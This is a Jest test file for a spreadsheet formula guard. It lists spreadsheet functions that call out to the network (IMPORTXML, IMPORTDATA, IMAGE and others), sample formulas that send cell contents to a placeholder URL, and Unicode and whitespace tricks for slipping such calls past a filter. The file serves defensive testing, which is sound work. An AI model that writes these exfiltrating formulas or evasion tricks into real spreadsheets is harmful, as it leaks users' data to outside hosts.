/**
 * @license
 * Copyright 2025 Google LLC
 * SPDX-License-Identifier: Apache-2.0
 */

import { describe, it, expect } from '@jest/globals';
import {
  scanFormula,
  findUnsafeFormula,
  describeUnsafeFormula,
} from '../../utils/formulaGuard';

describe('scanFormula', () => {
  const allowed: Array<[string, string]> = [
    ['plain sum', '=SUM(A1:A3)'],
    ['arithmetic', '=A1*2+B1/3'],
    ['nested IF and VLOOKUP', '=IF(A1>0,VLOOKUP(A1,Sheet2!A:B,2,FALSE),"n/a")'],
    ['lowercase allowed function', '=sum(a1:a3)'],
    ['blocked name inside a string literal', '="IMPORTXML(x)"'],
    ['blocked name in literal inside IF', '=IF(A1="IMPORTXML(","a","b")'],
    ['escaped quote inside literal', '="say ""hi"" IMPORTXML(x)"'],
    ['text with no function call', '-5'],
    ['plain minus text', '- note'],
    ['plain @ text', '@alice'],
    ['plain text', 'hello'],
    ['empty string', ''],
    ['non-ASCII inside a literal', '=IF(A1="caf\u00e9","\u00fc","\u00f6")'],
    ['single-quoted ASCII sheet name', "='Q3 Data'!A1+1"],
    ['plus prefix formula', '+SUM(A1:A3)'],
  ];
  it.each(allowed)('allows %s', (_name, text) => {
    expect(scanFormula(text)).toEqual({ ok: true });
  });

  const blockedFunction: Array<[string, string, string]> = [
    ['IMPORTXML', '=IMPORTXML("https://example.com";A1)', 'IMPORTXML'],
    ['IMPORTDATA', '=IMPORTDATA("https://x/?d="&A1)', 'IMPORTDATA'],
    ['IMPORTHTML', '=IMPORTHTML("https://x","table",1)', 'IMPORTHTML'],
    ['IMPORTFEED', '=IMPORTFEED("https://x")', 'IMPORTFEED'],
    ['IMPORTRANGE', '=IMPORTRANGE("abc","A1")', 'IMPORTRANGE'],
    ['IMAGE', '=IMAGE("https://x/?d="&A1)', 'IMAGE'],
    ['CONNECTEDSHEETS', '=CONNECTEDSHEETS("x")', 'CONNECTEDSHEETS'],
    ['unknown IMPORT-prefixed name', '=IMPORTFOO(A1)', 'IMPORTFOO'],
    ['lowercase', '=importxml("https://x")', 'IMPORTXML'],
    ['mixed case', '=ImPoRtXmL("https://x")', 'IMPORTXML'],
    ['space before paren', '=IMPORTXML ("https://x")', 'IMPORTXML'],
    [
      'tab and newline before paren',
      '=IMPORTXML\t\n("https://x")',
      'IMPORTXML',
    ],
    ['space inside the name', '=IMPORT XML("https://x")', 'IMPORTXML'],
    ['_xlfn prefix', '=_xlfn.IMPORTXML("https://x")', 'IMPORTXML'],
    ['_xlws prefix', '=_xlws.IMAGE("https://x")', 'IMAGE'],
    ['stacked prefixes', '=_xlfn._xlws.IMPORTXML("https://x")', 'IMPORTXML'],
    ['nested inside IF', '=IF(A1>0,IMPORTXML("https://x",A1),"")', 'IMPORTXML'],
    ['after a string literal', '="a"&IMAGE("https://x")', 'IMAGE'],
    ['after an escaped quote', '="a""b"&IMAGE("https://x")', 'IMAGE'],
    ['plus prefix', '+IMPORTXML("https://x")', 'IMPORTXML'],
    ['minus prefix', '-IMPORTXML("https://x")', 'IMPORTXML'],
    ['at prefix', '@IMPORTXML("https://x")', 'IMPORTXML'],
    ['leading whitespace', '  =IMPORTXML("https://x")', 'IMPORTXML'],
    ['leading unicode space', '\u00a0=IMPORTXML("https://x")', 'IMPORTXML'],
    ['joined to a preceding token', '=1+xIMPORTXML("https://x")', 'XIMPORTXML'],
  ];
  it.each(blockedFunction)('refuses %s', (_name, text, fn) => {
    expect(scanFormula(text)).toMatchObject({
      ok: false,
      reason: 'blocked_function',
      function: fn,
    });
  });

  const unbalanced: Array<[string, string]> = [
    ['one open quote', '=IF(A1,"abc)'],
    ['odd quotes after escape', '="a""b'],
    ['quote hiding a call', '="x&IMPORTXML("https://x")'],
  ];
  it.each(unbalanced)('refuses unbalanced quotes: %s', (_name, text) => {
    expect(scanFormula(text)).toMatchObject({
      ok: false,
      reason: 'unbalanced_quotes',
    });
  });

  const nonAscii: Array<[string, string]> = [
    [
      'Cyrillic lookalike in name',
      '=IMPORTXML("https://x")'.replace('I', '\u0406'),
    ],
    ['fullwidth letters', '=\uff29MPORTXML("https://x")'],
    ['zero-width space in name', '=IMPORT\u200bXML("https://x")'],
    ['zero-width joiner in name', '=IMPORT\u200dXML("https://x")'],
    ['soft hyphen in name', '=IMPORT\u00adXML("https://x")'],
    ['BOM in name', '=\ufeffIMPORTXML("https://x")'],
    ['non-ASCII in sheet name', "='Donn\u00e9es'!A1"],
    ['non-ASCII operator', '=A1\u2212B1'],
  ];
  it.each(nonAscii)('refuses non-ASCII outside literals: %s', (_name, text) => {
    expect(scanFormula(text)).toMatchObject({
      ok: false,
      reason: 'non_ascii',
    });
  });

  const curlyQuotes: Array<[string, string]> = [
    ['curly double', '="x\u201c&IMPORTXML("https://x")&\u201dy"'],
    ['low double', '="x\u201e&A1"'],
    ['fullwidth quote', '="x\uff02&A1"'],
  ];
  it.each(curlyQuotes)('refuses quote lookalikes in literals: %s', (_n, t) => {
    expect(scanFormula(t)).toMatchObject({ ok: false, reason: 'non_ascii' });
  });
});

describe('findUnsafeFormula', () => {
  it('returns undefined when nothing is a formula', () => {
    expect(
      findUnsafeFormula([['a', 1, true], ['=SUM(A1:A2)']]),
    ).toBeUndefined();
  });

  it('ignores numbers and booleans', () => {
    expect(findUnsafeFormula([[1, 2, false]])).toBeUndefined();
  });

  it('locates the offending cell', () => {
    const found = findUnsafeFormula([
      ['a', 'b'],
      ['c', '=IMPORTXML("https://x";A1)'],
    ]);
    expect(found).toMatchObject({
      row: 1,
      col: 1,
      scan: { ok: false, reason: 'blocked_function', function: 'IMPORTXML' },
    });
  });

  it('returns the first offending cell in row-major order', () => {
    const found = findUnsafeFormula([['=IMAGE("a")', '=IMPORTXML("b")']]);
    expect(found).toMatchObject({ row: 0, col: 0 });
  });
});

describe('describeUnsafeFormula', () => {
  it('names the function and the cell, and says not to retry', () => {
    const msg = describeUnsafeFormula({
      row: 1,
      col: 2,
      scan: { ok: false, reason: 'blocked_function', function: 'IMPORTXML' },
    });
    expect(msg).toContain('IMPORTXML');
    expect(msg).toContain('values[1][2]');
    expect(msg).toContain('row 2, column 3');
    expect(msg).toMatch(/nothing was written/i);
  });

  it('explains unbalanced quotes', () => {
    const msg = describeUnsafeFormula({
      row: 0,
      col: 0,
      scan: { ok: false, reason: 'unbalanced_quotes' },
    });
    expect(msg).toMatch(/quote/i);
    expect(msg).toContain('values[0][0]');
  });

  it('explains non-ASCII characters', () => {
    const msg = describeUnsafeFormula({
      row: 0,
      col: 0,
      scan: { ok: false, reason: 'non_ascii' },
    });
    expect(msg).toMatch(/ASCII/);
  });
});
